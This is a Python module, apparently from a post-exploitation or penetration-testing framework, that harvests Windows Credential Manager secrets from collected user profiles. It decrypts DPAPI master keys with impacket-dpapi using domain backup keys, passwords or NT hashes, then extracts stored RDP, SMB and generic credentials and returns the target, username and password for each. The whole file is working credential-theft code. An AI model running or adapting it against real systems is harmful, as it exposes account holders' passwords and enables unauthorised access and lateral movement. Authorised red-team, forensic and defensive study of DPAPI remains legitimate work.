import os
import glob
import re
import subprocess
from .base import BaseModule


class Module(BaseModule):
    name = "credman"
    description = "Credential Manager (RDP, SMB, generic)"

    # Windows Live / Microsoft Account service entries are not useful
    # credentials; they only add noise to loot and result files.
    NOISE_MARKERS = ('virtualapp/didlogical',)

    @classmethod
    def _is_noise(cls, target, username):
        text = f"{target or ''} {username or ''}".lower()
        return any(marker in text for marker in cls.NOISE_MARKERS)

    def _find_credential_files(self, root):
        empty_found = []
        search_dirs = [
            ('AppData', 'Roaming', 'Microsoft', 'Credentials'),
            ('AppData', 'Local', 'Microsoft', 'Credentials'),
        ]
        found_dirs = False
        files = []
        for sub in search_dirs:
            cred_path = os.path.join(root, *sub)
            if not os.path.isdir(cred_path):
                continue
            found_dirs = True
            for cf in glob.glob(os.path.join(cred_path, '*')):
                if not os.path.isfile(cf):
                    continue
                if os.path.getsize(cf) > 0:
                    files.append(cf)
                else:
                    empty_found.append(cf)
        if files:
            return files, None
        if empty_found:
            return None, f"Credentials files are empty (0 bytes): {empty_found[0]}"
        if found_dirs:
            return None, "Credentials directory exists but contains no files"
        return None, "no Credentials directory in Roaming/Local\\Microsoft\\Credentials"

    def _dump_raw(self, out, label, skip_banner=True):
        lines = []
        for src, stream in (("stdout", out.stdout or ""), ("stderr", out.stderr or "")):
            for line in stream.splitlines():
                s = line.strip()
                if not s:
                    continue
                if skip_banner and (s.startswith("Impacket v") or s.startswith("Copyright")):
                    continue
                lines.append((src, line))
        if not lines:
            return
        self.log_debug(f"{label} — raw output:")
        for src, line in lines:
            if src == "stderr":
                self.log_debug(f"  stderr: {line}")
            else:
                self.log_debug(f"  {line}")

    def _try_masterkey(self, mk_file, sid):
        for bk in self.backup_keys:
            self.log_info(f"credman: trying .pvk {os.path.basename(bk)} for {os.path.basename(mk_file)}")
            cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-pvk', bk]
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
                if m:
                    self.log_success(f"credman: master key {os.path.basename(mk_file)} decrypted via .pvk")
                    return m.group(1)
                self.log_info(
                    f"credman: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_file)}"
                )
                self._dump_raw(
                    out,
                    f"credman: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_file)}",
                )
            except Exception as e:
                self.log_info(f"credman: .pvk error: {e}")

        for cred in self.creds:
            if cred['type'] == 'password':
                cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-sid', sid, '-password', cred['secret']]
                label = "password"
            elif cred['type'] == 'hash':
                cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-sid', sid, '-key', f"0x{cred['secret']}"]
                label = "hash"
            else:
                continue
            self.log_info(f"credman: trying {label} for {os.path.basename(mk_file)}")
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
                if m:
                    self.log_success(f"credman: master key {os.path.basename(mk_file)} decrypted via {label}")
                    return m.group(1)
                self.log_info(
                    f"credman: {label} did not decrypt {os.path.basename(mk_file)}"
                )
                self._dump_raw(
                    out,
                    f"credman: {label} did not decrypt {os.path.basename(mk_file)}",
                )
            except Exception as e:
                self.log_info(f"credman: {label} error: {e}")
        return None

    def _decrypt_all_masterkeys(self, protect_dirs):
        """Decrypt every master key once. Returns list of (mk_name, mk_hex)."""
        out_list = []
        for pdir in protect_dirs:
            sid = os.path.basename(pdir)
            for mk_file in sorted(glob.glob(os.path.join(pdir, '*'))):
                if not os.path.isfile(mk_file):
                    continue
                name = os.path.basename(mk_file)
                if name in ('Preferred', 'BK-TEST') or name.startswith('BK-'):
                    continue
                mk_hex = self._try_masterkey(mk_file, sid)
                if mk_hex:
                    out_list.append((name, mk_hex))
        return out_list

    def _try_credential(self, cf, masterkey_hex):
        """Run impacket-dpapi credential with one key. Returns (target, username, password) or None."""
        cmd = ['impacket-dpapi', 'credential', '-file', cf, '-key', masterkey_hex]
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        except Exception as e:
            self.log_info(f"credman: credential error: {e}")
            return None

        target = username = password = None
        for line in out.stdout.splitlines():
            if 'Target' in line:
                target = line.split(':', 1)[-1].strip()
            elif 'Username' in line:
                username = line.split(':', 1)[-1].strip()
            elif 'Unknown' in line and not password:
                password = line.split(':', 1)[-1].strip()

        if target and username:
            return target, username, password or ''

        if self.debug:
            self.log_debug(f"credman: credential output for {os.path.basename(cf)} (key={masterkey_hex[:12]}...):")
            if out.stdout:
                for line in out.stdout.splitlines():
                    self.log_debug(f"  {line}")
            if out.stderr:
                for line in out.stderr.splitlines():
                    self.log_debug(f"  stderr: {line}")
        return None

    def process(self, ip, user, user_dir):
        root = self.user_root(ip, user)
        protect_base = os.path.join(root, 'AppData', 'Roaming', 'Microsoft', 'Protect')
        if not os.path.isdir(protect_base):
            self.log_info("credman: no Protect directory")
            return None

        protect_dirs = glob.glob(os.path.join(protect_base, 'S-1-5-*'))
        if not protect_dirs:
            self.log_info("credman: no S-1-5-* subdirectory under Protect")
            return None

        self.log_info(f"credman: scanning {protect_base}")

        cred_files, reason = self._find_credential_files(root)
        if not cred_files:
            self.log_info(f"credman: {reason}")
            return None

        self.log_info("credman: decrypting master keys...")
        master_keys = self._decrypt_all_masterkeys(protect_dirs)
        if not master_keys:
            self.log_info("credman: no master key decrypted")
            return None
        self.log_info(f"credman: {len(master_keys)} master key(s) available")

        results = []
        for cf in cred_files:
            self.log_info(f"credman: reading {cf}")
            recovered = False
            for mk_name, mk_hex in master_keys:
                parsed = self._try_credential(cf, mk_hex)
                if parsed:
                    target, username, password = parsed
                    if self._is_noise(target, username):
                        self.log_info(
                            f"credman: skipping system artifact "
                            f"{target} | {username}"
                        )
                        recovered = True
                        break
                    results.append((target, username, password))
                    self.log_success(
                        f"credman: recovered from {os.path.basename(cf)} "
                        f"(key {mk_name}): {target} | {username}"
                    )
                    recovered = True
                    break
            if not recovered:
                self.log_info(f"credman: no target/username parsed from {cf} with any master key")

        if not results:
            self.log_info(f"credman: no credentials recovered ({len(cred_files)} file(s) tried)")
        else:
            self.log_info(f"credman: recovered {len(results)} credential(s)")
        return results
